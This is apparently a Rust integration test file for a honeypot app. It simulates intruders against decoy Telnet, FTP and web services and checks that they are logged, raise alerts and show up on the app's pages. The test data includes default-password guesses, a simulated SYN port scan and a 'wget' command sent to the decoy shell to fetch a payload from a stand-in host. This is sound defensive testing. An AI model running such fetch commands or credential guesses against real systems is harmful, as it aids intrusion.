//! The whole app on this machine: its real pages, sockets and jobs, with
//! `curl` stood in for and decoys on free ports.

mod common;

use common::{NAME, Rig, SERVICES, fresh, lint, rig};
use honeypot::decoy::Kind;
use honeypot::engine::State;
use honeypot::packet::{Packet, Probe, SYN};
use std::io::Read;
use std::net::TcpStream;

#[test]
fn an_intruder_is_logged_noticed_and_kept() {
    let mut r = rig("intruder");
    assert_eq!(r.hive.engine().state, State::On);
    assert_eq!(r.hive.engine().open_decoys().len(), 7);
    let mut s = r.connect(Kind::Telnet);
    for p in ["admin", "1234"] {
        r.say(&mut s, "root\r\n");
        assert!(r.say(&mut s, &format!("{p}\r\n")).contains("incorrect"));
    }
    r.say(&mut s, "root\r\n");
    assert!(r.say(&mut s, "toor\r\n").contains("root@NAS-BACKUP"));
    r.say(&mut s, "wget http://203.0.113.5/x\r\n");
    drop(s);
    r.d.pump(50);
    r.pass(6);

    let key = {
        let e = r.hive.engine();
        let p = &e.book.people()[0];
        assert_eq!((p.did.logins, p.did.commands, p.did.inside), (3, 1, true));
        assert!(p.suspicious());
        p.key.clone()
    };
    let n = r.d.notices();
    assert_eq!(n.len(), 1);
    assert!(n[0].body.starts_with("Ran 1 command inside"), "{n:?}");
    assert!(r.home.join(format!("data/log/{key}.jsonl")).exists());

    // The same pages a user would open, each within the design rules.
    lint(&mut r.d, "home");
    for (keys, page) in [("5", "log"), ("enter", "attacker"), ("enter", "event")] {
        r.press(keys);
        lint(&mut r.d, page);
    }
    assert_eq!(r.d.depth(), 4);
    let log = std::fs::read_to_string(r.home.join(format!("data/log/{key}.jsonl"))).unwrap();
    for part in [r#""from":"127.0.0.1:"#, r#""seconds":"#, r#""sent":"#] {
        assert!(log.contains(part), "{part}: {log}");
    }

    r.d.terminate();
    assert!(r.d.quit());
}

#[test]
fn a_look_raises_no_alert() {
    let mut r = rig("look");
    let s = r.connect(Kind::Web);
    drop(s);
    r.pass(20);
    assert_eq!(r.hive.engine().book.people().len(), 1);
    assert_eq!(r.hive.engine().suspicious(), 0);
    assert!(r.d.notices().is_empty());
}

#[test]
fn stop_closes_the_ports() {
    let mut r = rig("stop");
    let port = r.hive.engine().port_of(Kind::Ftp).unwrap();
    r.press("6");
    assert_eq!(r.hive.engine().state, State::Off);
    r.d.pump(20);
    assert!(TcpStream::connect(("127.0.0.1", port)).is_err());
    lint(&mut r.d, "stopped");
    r.press("enter");
    assert_eq!(r.hive.engine().state, State::On);
}

#[test]
fn idle_it_never_wakes() {
    let mut r = rig("idle");
    r.pass(5);
    // The clock's own minute is the SDK's.
    assert!(r.d.idle_wakes(600_000) <= 10);
}

/// The sweep goes round once for news, then the screen rests. Under another
/// page it stays still.
#[test]
fn news_moves_the_radar_once() {
    let mut r = rig("sweep");
    r.pass(5);
    let frames = |r: &mut Rig| {
        let before = r.d.frames();
        r.d.wait(3000);
        r.d.frames() - before
    };
    assert!(frames(&mut r) < 4);
    let mut s = r.connect(Kind::Ftp);
    r.say(&mut s, "USER admin\r\n");
    assert!(frames(&mut r) > 20);
    assert!(frames(&mut r) < 4);
    r.press("5");
    r.say(&mut s, "PASS s3cret\r\n");
    assert!(frames(&mut r) < 4);
}

#[test]
fn a_crowd_of_connections_is_held_off() {
    let mut r = rig("crowd");
    let port = r.hive.engine().port_of(Kind::Ftp).unwrap();
    let all: Vec<_> = (0..20)
        .filter_map(|_| TcpStream::connect(("127.0.0.1", port)).ok())
        .collect();
    r.d.pump(200);
    let mut open = 0;
    for s in &all {
        s.set_nonblocking(true).unwrap();
        let mut b = [0; 8];
        open += usize::from((&*s).read(&mut b).is_ok_and(|n| n > 0));
    }
    assert_eq!(open, 8);
}

#[test]
fn enter_starts_it_and_it_starts_so_next_time() {
    let mut r = fresh("first", |_| {});
    r.d.pump(20);
    lint(&mut r.d, "off");
    r.press("6");
    assert_eq!(r.hive.engine().state, State::Off, "Stop is not there yet");
    r.press("enter").pump(50);
    assert_eq!((r.d.depth(), r.hive.engine().state), (1, State::On));
}

#[test]
fn a_name_is_typed_and_checked() {
    let mut r = rig("name");
    r.setting(NAME);
    lint(&mut r.d, "name");
    r.press("type !\nenter");
    assert_eq!(
        r.d.dialog().unwrap().1,
        Some("Only letters, digits and hyphens")
    );
    r.press("esc\nenter");
    r.press(&"backspace\n".repeat(15));
    r.press("type sql-prod-01\nenter").pump(50);
    assert_eq!(r.hive.engine().setup.name, "SQL-PROD-01");
    assert_eq!(r.hive.engine().state, State::On);
}

#[test]
fn new_services_change_the_decoys() {
    let mut r = rig("services");
    r.setting(SERVICES);
    lint(&mut r.d, "services");
    r.press("home\ndown\nenter").pump(50);
    let e = r.hive.engine();
    assert_eq!(e.setup.name, "FINANCE-DB");
    assert!(e.open_decoys().contains(&Kind::Postgres));
    assert_eq!(e.state, State::On);
}

#[test]
fn the_day_shows_an_attack() {
    let mut r = rig("export");
    let mut s = r.connect(Kind::Ftp);
    r.say(&mut s, "USER admin\r\n");
    r.say(&mut s, "PASS s3cret\r\n");
    r.pass(6);
    r.press("5");
    lint(&mut r.d, "log");
    r.press("esc");
    let day = r.hive.engine().book.activity(r.hive.engine().now().wall);
    assert!(day.last().unwrap().1 > 0, "{day:?}");
}

#[test]
fn a_silent_scan_alerts_and_trust_silences_it() {
    let mut r = rig("scan");
    let syn = |port| {
        Packet::Probe(Probe {
            src: "192.0.2.77".parse().unwrap(),
            dst: r
                .hive
                .engine()
                .net
                .ours
                .first()
                .copied()
                .unwrap_or([127, 0, 0, 1].into()),
            port,
            flags: SYN,
            ttl: 50,
            window: 1024,
            options: vec![2],
        })
    };
    let packets: Vec<Packet> = (1..=30).map(syn).collect();
    r.hive.inject(packets);
    r.d.pump(30);
    r.pass(6);
    assert_eq!(r.d.notices().len(), 1);
    assert_eq!(r.d.notices()[0].body, "Scanned 5 ports");
    r.pass(8);
    r.press("5\nenter");
    lint(&mut r.d, "scan");
    r.press("7");
    lint(&mut r.d, "info");
    r.press("esc");
    r.press("5");
    r.d.pump(20);
    assert_eq!(r.hive.engine().suspicious(), 0);
    assert_eq!(r.hive.engine().book.people()[0].did.scanned, 30);
    assert!(r.d.notices().is_empty());
}
